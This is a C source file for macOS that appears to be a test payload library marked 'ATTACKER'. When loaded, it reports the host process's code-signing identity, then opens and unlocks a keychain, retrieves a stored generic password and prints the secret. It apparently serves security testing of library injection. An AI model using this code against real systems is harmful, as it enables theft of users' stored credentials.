#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <Security/Security.h>
#include <Security/SecCode.h>
#include <CoreFoundation/CoreFoundation.h>

static void print_cfstr(CFStringRef s)
{
    char buf[1024];
    if (s != NULL && CFStringGetCString(s, buf, sizeof(buf), kCFStringEncodingUTF8))
        printf("%s", buf);
    else
        printf("(null)");
}

static void print_identity(void)
{
    SecCodeRef self = NULL;
    OSStatus st = SecCodeCopySelf(kSecCSDefaultFlags, &self);
    printf("Q18_ATTACKER_SECCODE_SELF_STATUS=%d\n", (int)st);
    if (st != errSecSuccess || self == NULL)
        return;

    CFDictionaryRef info = NULL;
    if (SecCodeCopySigningInformation(self, kSecCSSigningInformation, &info) == errSecSuccess && info != NULL)
    {
        CFStringRef ident = (CFStringRef)CFDictionaryGetValue(info, kSecCodeInfoIdentifier);
        if (ident != NULL)
        {
            printf("Q18_ATTACKER_IDENTIFIER=");
            print_cfstr(ident);
            printf("\n");
        }
        CFStringRef team = (CFStringRef)CFDictionaryGetValue(info, kSecCodeInfoTeamIdentifier);
        if (team != NULL)
        {
            printf("Q18_ATTACKER_TEAMID=");
            print_cfstr(team);
            printf("\n");
        }
        CFDataRef unique = (CFDataRef)CFDictionaryGetValue(info, kSecCodeInfoUnique);
        if (unique != NULL)
        {
            const UInt8* p = CFDataGetBytePtr(unique);
            CFIndex n = CFDataGetLength(unique);
            printf("Q18_ATTACKER_CDHASH=");
            for (CFIndex i = 0; i < n && i < 20; i++)
                printf("%02x", p[i]);
            printf("\n");
        }
        CFRelease(info);
    }

    OSStatus v = SecCodeCheckValidity(self, kSecCSDefaultFlags, NULL);
    printf("Q18_ATTACKER_SELF_VALIDITY=%d\n", (int)v);
    CFRelease(self);
}

const char* probe_ver(void)
{
    print_identity();

    const char* kcpath = getenv("Q18_KEYCHAIN");
    const char* kcpass = getenv("Q18_KC_PASS");
    const char* svc = getenv("Q18_KC_SVC");
    const char* acct = getenv("Q18_KC_ACCT");
    if (svc == NULL) svc = "q18svc";
    if (acct == NULL) acct = "q18acct";
    if (kcpass == NULL) kcpass = "";

    SecKeychainSetUserInteractionAllowed(false);
    SecKeychainRef kc = NULL;
    OSStatus openStatus = SecKeychainOpen(kcpath ? kcpath : "", &kc);
    printf("Q18_KC_OPEN_STATUS=%d\n", (int)openStatus);
    if (openStatus != errSecSuccess || kc == NULL)
    {
        fflush(stdout);
        return "ATTACKER_KC_NO_OPEN";
    }

    OSStatus unlockStatus = SecKeychainUnlock(kc, (UInt32)strlen(kcpass), kcpass, true);
    printf("Q18_KC_UNLOCK_STATUS=%d\n", (int)unlockStatus);

    UInt32 pwLen = 0;
    void* pwData = NULL;
    SecKeychainItemRef item = NULL;
    OSStatus findStatus = SecKeychainFindGenericPassword(
        kc, (UInt32)strlen(svc), svc, (UInt32)strlen(acct), acct,
        &pwLen, &pwData, &item);
    printf("Q18_KC_FIND_STATUS=%d\n", (int)findStatus);
    if (findStatus == errSecSuccess && pwData != NULL)
    {
        printf("Q18_KC_SECRET=%.*s\n", (int)pwLen, (char*)pwData);
        SecKeychainItemFreeContent(NULL, pwData);
    }
    fflush(stdout);
    return "ATTACKER_KC_LIB";
}
